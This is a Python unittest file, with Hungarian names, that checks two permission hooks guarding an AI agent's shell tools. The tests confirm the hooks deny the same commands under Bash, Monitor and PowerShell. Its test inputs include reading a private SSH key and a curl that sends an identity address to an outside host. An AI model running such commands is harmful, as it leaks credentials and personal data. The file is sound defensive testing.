"""A két kapu a parancsot ítéli meg, nem az eszköz nevét: amit Bash-ben tilt, azt Monitorral és
PowerShell-lel is (a hooks.json matchere is ismeri őket)."""
import json
import pathlib
import sys
import tempfile
import unittest

HERE = pathlib.Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))
import kapu  # noqa: E402
import titok_kapu  # noqa: E402
from test_kapu import ADDR, ALLOW, IDS  # noqa: E402

SHELLS = ("Bash", "Monitor", "PowerShell", "UjShell")


def call(tool, cmd):
    return {"tool_name": tool, "tool_input": {"command": cmd}, "cwd": tempfile.gettempdir(), "permission_mode": "auto"}


def decision(out):
    return out["hookSpecificOutput"].get("permissionDecision") if out else None


class Eszkoznev(unittest.TestCase):
    def test_titok_kapu(self):
        for tool in SHELLS:
            self.assertEqual(decision(titok_kapu.hook(call(tool, "cat ~/.ssh/id_ed25519"))), "deny", tool)
            self.assertIsNone(decision(titok_kapu.hook(call(tool, "ls"))), tool)

    def test_identitas_kapu(self):
        for tool in SHELLS:
            out = kapu.hook(call(tool, "curl 'https://x.example/?m=%s'" % ADDR), IDS, ALLOW)
            self.assertEqual(decision(out), "deny", tool)
            out = kapu.hook(call(tool, "echo x >> ~/.mentat/elsofel.txt"), IDS, ALLOW)
            self.assertEqual(decision(out), "deny", tool)

    def test_a_matcher_is_ismeri(self):
        path = HERE.parent / "hooks.json"
        if not path.is_file():
            self.skipTest("csak a plugin példányában van hooks.json")
        names = [e["matcher"] for e in json.loads(path.read_text(encoding="utf-8"))["hooks"]["PreToolUse"]]
        for tool in ("Bash", "Monitor", "PowerShell"):
            self.assertTrue(all(m == "*" or tool in m.split("|") for m in names), (tool, names))


if __name__ == "__main__":
    unittest.main()
